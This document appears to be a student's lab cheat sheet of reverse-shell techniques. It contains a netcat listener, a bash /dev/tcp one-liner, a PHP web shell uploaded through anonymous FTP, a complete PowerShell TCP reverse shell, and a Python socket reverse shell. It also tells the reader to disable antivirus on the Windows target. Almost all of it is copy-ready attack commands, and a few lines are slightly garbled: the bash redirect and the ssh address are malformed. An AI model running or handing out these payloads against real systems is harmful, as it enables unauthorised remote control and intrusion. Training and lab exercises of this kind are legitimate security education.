## Bash Reverse Shell
- On kali start ta listener:

       nc -nlvp 4449

- connect to the target machine and run the following: 

Kali

       ssh jude.lindale@cyber@10.0.17.200
       /bin/bash -i >& /dev/tcp/<ip_address>/<port_number> ->&1

- the ip address is the ip address of the listener
- the port is the port that the listener is listening on

## Web Reverse Shell on Apache and Linux
- on kali start a listener:

       nc -nlvp 4449

- on the target place a reverse shell:
- once the file is copied change the ip and port in the php file to the ip of the kali box and the port 4449

       cp /usr/share/webshells/php/php-reverse-shell.php /home/champuser/jude-rev-shell.php
       ftp 10.0.5.25
       anonymous
       password
       cd upload
       put jude-rev-shell.php

- once the reverse shell is on the target navigate to the shell through a browser 

## Windows Powershell Reverse Shell
- kali as the listener run:

       nc -nlvp 4449

- on windows in CMD run the following:

       powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

- in the command change the ip to be that ip of the kali box and the port of the listener
- make sure that AV is turned off on the windows box

## Python Reverse Shell
- open two command prompts in kali:
command prompt 1

       nc -nlvp 4449

command prompt 2

       python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip_address>",<port_number>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

- in the command change the ip section to be the ip of the kali box and the port of the listener